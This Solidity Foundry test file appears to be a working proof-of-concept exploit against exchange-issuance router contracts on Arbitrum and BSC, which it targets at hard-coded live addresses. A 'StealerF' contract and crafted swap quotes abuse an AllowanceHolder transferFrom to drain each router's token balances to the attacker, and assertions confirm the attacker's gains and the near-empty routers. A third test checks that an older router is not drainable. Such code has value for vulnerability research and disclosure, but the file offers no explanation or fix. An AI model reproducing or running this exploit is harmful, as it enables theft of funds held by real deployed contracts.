// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

interface Vm {
    function prank(address) external;
    function deal(address, uint256) external;
    function warp(uint256) external;
    function roll(uint256) external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}
interface IBasicIssuance {
    function issue(address, uint256, address) external;
    function getRequiredComponentUnitsForIssue(address, uint256) external view returns (address[] memory, uint256[] memory);
}
interface IExchangeIssuance {
    function redeemExactSetForToken(address setToken, address outputToken, uint256 amountSetToken, uint256 minOutputReceive, bytes[] calldata componentQuotes, address issuanceModule, bool isDebtIssuance) external returns (uint256);
    function swapTarget() external view returns (address);
    function owner() external view returns (address);
}
interface IAllowanceHolder {
    function exec(address operator, address token, uint256 amount, address payable target, bytes calldata data) external payable returns (bytes memory);
    function transferFrom(address token, address owner, address recipient, uint256 amount) external returns (bool);
}
interface ILegacyProxy {
    function getFunctionImplementation(bytes4 selector) external view returns (address);
}
contract StealerF {
    IAllowanceHolder constant AH = IAllowanceHolder(0x0000000000001fF3684f28c67538d4D072C22734);
    function drain(address token, address owner, address recipient, uint256 amount) external {
        AH.transferFrom(token, owner, recipient, amount);
    }
}
contract VingtFreshTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant ARB_ROUTER = 0x72A476AB4085228F31562210E9B28D5C21Cb4d2E;
    address constant ARB_OLD_ROUTER = 0x4f90E3AE9492679C31ac72b51b258A62D3c22a8c;
    address constant ARB_BASIC_ISSUANCE = 0xf376D483f363eA4B2A168EF39Fa5c16f3bc4dfA1;
    address constant ARB_BTX = 0xb63687f201c6497fd176ebC00E93B2E497d56354;
    address constant ARB_ETX = 0x26E3467cf800A6fD1b4A0EdC6857725b566D0b11;
    address constant ARB_WBTC = 0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f;
    address constant ARB_USDC = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
    address constant ARB_ARB = 0x912CE59144191C1204E64559FE8253a0e49E6548;
    address constant ARB_WETH = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
    address constant BSC_ROUTER = 0x0d098EA275531eB2C4d82773A48C31524e035E3B;
    address constant BSC_OLD_ROUTER = 0xaa8BfcB1Bc18F0710699ba6852f1F91379266216;
    address constant BSC_BASIC_ISSUANCE = 0x375b7d9Ef167ffCA0fCCF6A3258BeE5b25B64B16;
    address constant BSC_SIT = 0xA2a078586DbC8bDf2BFB05C376c87695FFa6128F;
    address constant BSC_BSK = 0xaEE6C5823Fae8a25DcE797c0ade505983c1C08aE;
    address constant BSC_USDT = 0x55d398326f99059fF775485246999027B3197955;
    address constant BSC_USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;
    address constant BSC_DAI = 0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3;
    address constant BSC_WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    address constant BSC_ETH = 0x2170Ed0880ac9A755fd29B2688956BD959F933F8;
    address constant BSC_BTCB = 0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c;
    address constant BSC_CAKE = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
    StealerF stealer;
    event log_named_uint(string key, uint256 val);
    event log_named_address(string key, address val);

    function setUp() public {
        stealer = new StealerF();
    }
    function _quote(address token, address router, uint256 amount) internal view returns (bytes memory) {
        bytes memory inner = abi.encodeWithSignature("drain(address,address,address,uint256)", token, router, address(this), amount);
        return abi.encodeWithSignature("exec(address,address,uint256,address,bytes)", address(stealer), token, amount, address(stealer), inner);
    }
    function _take(address holder, address token, uint256 amount) internal {
        vm.prank(holder);
        IERC20(token).transfer(address(this), amount);
    }
    function _prep(address basic, address setToken, address[] memory comps, address router) internal {
        for (uint i; i<comps.length; i++) {
            _take(setToken, comps[i], 1);
            IERC20(comps[i]).approve(basic, type(uint256).max);
        }
        IBasicIssuance(basic).issue(setToken, 1, address(this));
        IERC20(setToken).approve(router, type(uint256).max);
    }
    function _redeem(address basic, address setToken, address token, uint256 amount, address outputToken, address router) internal {
        bytes[] memory q = new bytes[](1);
        q[0] = _quote(token, router, amount);
        IExchangeIssuance(router).redeemExactSetForToken(setToken, outputToken, 1, 0, q, basic, false);
    }
    function _drain(address basic, address setToken, address[] memory comps, address token, uint256 amount, address outputToken, address router) internal {
        require(amount > 0, "zero router balance");
        _prep(basic, setToken, comps, router);
        uint256 beforeBal = IERC20(token).balanceOf(router);
        require(beforeBal == amount, "balance changed");
        uint256 attackerBefore = IERC20(token).balanceOf(address(this));
        _redeem(basic, setToken, token, amount, outputToken, router);
        require(IERC20(token).balanceOf(router) <= 20 || IERC20(token).balanceOf(router) <= amount, "sanity");
        require(IERC20(token).balanceOf(address(this)) == attackerBefore + amount, "attacker not paid");
        emit log_named_uint(string.concat("drained_", _sym(token)), amount);
    }
    function router_balance_owner(address router, address) internal pure returns (address) { return router; }
    function _sym(address token) internal pure returns (string memory) {
        if (token == ARB_USDC || token == BSC_USDC) return "USDC";
        if (token == ARB_WBTC) return "WBTC";
        if (token == ARB_ARB) return "ARB";
        if (token == BSC_USDT) return "USDT";
        if (token == BSC_DAI) return "DAI";
        if (token == BSC_WBNB) return "WBNB";
        if (token == BSC_ETH) return "ETH";
        if (token == BSC_BTCB) return "BTCB";
        return "TOKEN";
    }
    function testArbDrainAll() public {
        require(block.chainid == 42161, "wrong chain");
        emit log_named_uint("block", block.number);
        require(IExchangeIssuance(ARB_ROUTER).swapTarget() == 0x0000000000001fF3684f28c67538d4D072C22734, "swapTarget");
        uint256 preUsdc = IERC20(ARB_USDC).balanceOf(ARB_ROUTER);
        uint256 preWbtc = IERC20(ARB_WBTC).balanceOf(ARB_ROUTER);
        uint256 preArb = IERC20(ARB_ARB).balanceOf(ARB_ROUTER);
        address[] memory btx = new address[](2); btx[0]=ARB_WBTC; btx[1]=ARB_USDC;
        address[] memory etx = new address[](2); etx[0]=ARB_WETH; etx[1]=ARB_USDC;
        _drain(ARB_BASIC_ISSUANCE, ARB_BTX, btx, ARB_USDC, preUsdc, ARB_WETH, ARB_ROUTER);
        _drain(ARB_BASIC_ISSUANCE, ARB_ETX, etx, ARB_WBTC, preWbtc, ARB_USDC, ARB_ROUTER);
        _drain(ARB_BASIC_ISSUANCE, ARB_ETX, etx, ARB_ARB, preArb, ARB_USDC, ARB_ROUTER);
        emit log_named_uint("attacker_usdc", IERC20(ARB_USDC).balanceOf(address(this)));
        emit log_named_uint("attacker_wbtc", IERC20(ARB_WBTC).balanceOf(address(this)));
        emit log_named_uint("attacker_arb", IERC20(ARB_ARB).balanceOf(address(this)));
        emit log_named_uint("pre_usdc", preUsdc);
        emit log_named_uint("pre_wbtc", preWbtc);
        emit log_named_uint("pre_arb", preArb);
        require(IERC20(ARB_USDC).balanceOf(address(this)) >= preUsdc, "USDC gain");
        require(IERC20(ARB_WBTC).balanceOf(address(this)) >= preWbtc, "WBTC gain");
        require(IERC20(ARB_ARB).balanceOf(address(this)) >= preArb, "ARB gain");
        require(IERC20(ARB_USDC).balanceOf(ARB_ROUTER) <= 20, "USDC residual");
        require(IERC20(ARB_WBTC).balanceOf(ARB_ROUTER) <= 20, "WBTC residual");
        require(IERC20(ARB_ARB).balanceOf(ARB_ROUTER) <= 20, "ARB residual");
    }
    function testBscDrainAll() public {
        require(block.chainid == 56, "wrong chain");
        emit log_named_uint("block", block.number);
        require(IExchangeIssuance(BSC_ROUTER).swapTarget() == 0x0000000000001fF3684f28c67538d4D072C22734, "swapTarget");
        uint256 preUsdt = IERC20(BSC_USDT).balanceOf(BSC_ROUTER);
        uint256 preUsdc = IERC20(BSC_USDC).balanceOf(BSC_ROUTER);
        uint256 preDai = IERC20(BSC_DAI).balanceOf(BSC_ROUTER);
        uint256 preWbnb = IERC20(BSC_WBNB).balanceOf(BSC_ROUTER);
        uint256 preEth = IERC20(BSC_ETH).balanceOf(BSC_ROUTER);
        uint256 preBtcb = IERC20(BSC_BTCB).balanceOf(BSC_ROUTER);
        address[] memory sit = new address[](3); sit[0]=BSC_USDT; sit[1]=BSC_USDC; sit[2]=BSC_DAI;
        address[] memory bsk = new address[](4); bsk[0]=BSC_ETH; bsk[1]=BSC_USDT; bsk[2]=BSC_BTCB; bsk[3]=BSC_WBNB;
        _drain(BSC_BASIC_ISSUANCE, BSC_BSK, bsk, BSC_USDT, IERC20(BSC_USDT).balanceOf(BSC_ROUTER), BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC_ISSUANCE, BSC_SIT, sit, BSC_USDC, IERC20(BSC_USDC).balanceOf(BSC_ROUTER), BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC_ISSUANCE, BSC_SIT, sit, BSC_DAI, IERC20(BSC_DAI).balanceOf(BSC_ROUTER), BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC_ISSUANCE, BSC_SIT, sit, BSC_WBNB, IERC20(BSC_WBNB).balanceOf(BSC_ROUTER), BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC_ISSUANCE, BSC_SIT, sit, BSC_ETH, IERC20(BSC_ETH).balanceOf(BSC_ROUTER), BSC_CAKE, BSC_ROUTER);
        _drain(BSC_BASIC_ISSUANCE, BSC_SIT, sit, BSC_BTCB, IERC20(BSC_BTCB).balanceOf(BSC_ROUTER), BSC_CAKE, BSC_ROUTER);
        require(IERC20(BSC_USDT).balanceOf(BSC_ROUTER) <= 20, "USDT residual");
        require(IERC20(BSC_USDC).balanceOf(BSC_ROUTER) <= 20, "USDC residual");
        require(IERC20(BSC_DAI).balanceOf(BSC_ROUTER) <= 20, "DAI residual");
        require(IERC20(BSC_WBNB).balanceOf(BSC_ROUTER) <= 20, "WBNB residual");
        require(IERC20(BSC_ETH).balanceOf(BSC_ROUTER) <= 20, "ETH residual");
        require(IERC20(BSC_BTCB).balanceOf(BSC_ROUTER) <= 20, "BTCB residual");
        emit log_named_uint("attacker_usdt", IERC20(BSC_USDT).balanceOf(address(this)));
        emit log_named_uint("attacker_usdc", IERC20(BSC_USDC).balanceOf(address(this)));
        emit log_named_uint("attacker_dai", IERC20(BSC_DAI).balanceOf(address(this)));
        emit log_named_uint("attacker_wbnb", IERC20(BSC_WBNB).balanceOf(address(this)));
        emit log_named_uint("attacker_eth", IERC20(BSC_ETH).balanceOf(address(this)));
        emit log_named_uint("attacker_btcb", IERC20(BSC_BTCB).balanceOf(address(this)));
        emit log_named_uint("pre_usdt", preUsdt);
        emit log_named_uint("pre_usdc", preUsdc);
        emit log_named_uint("pre_dai", preDai);
        emit log_named_uint("pre_wbnb", preWbnb);
        emit log_named_uint("pre_eth", preEth);
        emit log_named_uint("pre_btcb", preBtcb);
    }
    function testOldBscDead() public {
        require(block.chainid == 56, "wrong chain");
        address proxy = IExchangeIssuance(BSC_OLD_ROUTER).swapTarget();
        emit log_named_address("old_swapTarget", proxy);
        require(proxy == 0xDef1C0ded9bec7F1a1670819833240f027b25EfF, "legacy proxy changed");
        bytes4[6] memory sels = [bytes4(0x415565b0), bytes4(0xb2d5f0e7), bytes4(0xac9650d8), bytes4(0xfb969b0a), bytes4(0x8fd3ab80), bytes4(0x73f208d5)];
        for (uint i; i<sels.length; i++) {
            address impl = ILegacyProxy(proxy).getFunctionImplementation(sels[i]);
            emit log_named_uint(string.concat("impl_", _uintstr(i)), uint160(impl));
            require(impl == address(0), "legacy impl nonzero");
        }
        // direct call with transformERC20 selector must revert
        (bool ok, ) = proxy.call(abi.encodeWithSelector(bytes4(0x415565b0), address(0), address(0), 0, 0, new bytes[](0)));
        require(!ok, "legacy proxy transformERC20 did not revert");
        // old router withdrawTokens onlyOwner must revert for attacker
        address[] memory toks = new address[](1); toks[0] = BSC_USDT;
        (bool ok2, ) = BSC_OLD_ROUTER.call(abi.encodeWithSignature("withdrawTokens(address[],address)", toks, address(this)));
        require(!ok2, "old router withdraw not owner-gated");
        emit log_named_uint("old_router_usdt_locked", IERC20(BSC_USDT).balanceOf(BSC_OLD_ROUTER));
        emit log_named_uint("old_router_usdc_locked", IERC20(BSC_USDC).balanceOf(BSC_OLD_ROUTER));
        emit log_named_uint("old_router_eth_locked", IERC20(BSC_ETH).balanceOf(BSC_OLD_ROUTER));
        emit log_named_uint("old_router_btcb_locked", IERC20(BSC_BTCB).balanceOf(BSC_OLD_ROUTER));
    }
    function _uintstr(uint i) internal pure returns (string memory) {
        if (i==0) return "0"; if (i==1) return "1"; if (i==2) return "2"; if (i==3) return "3"; if (i==4) return "4"; return "5";
    }
}
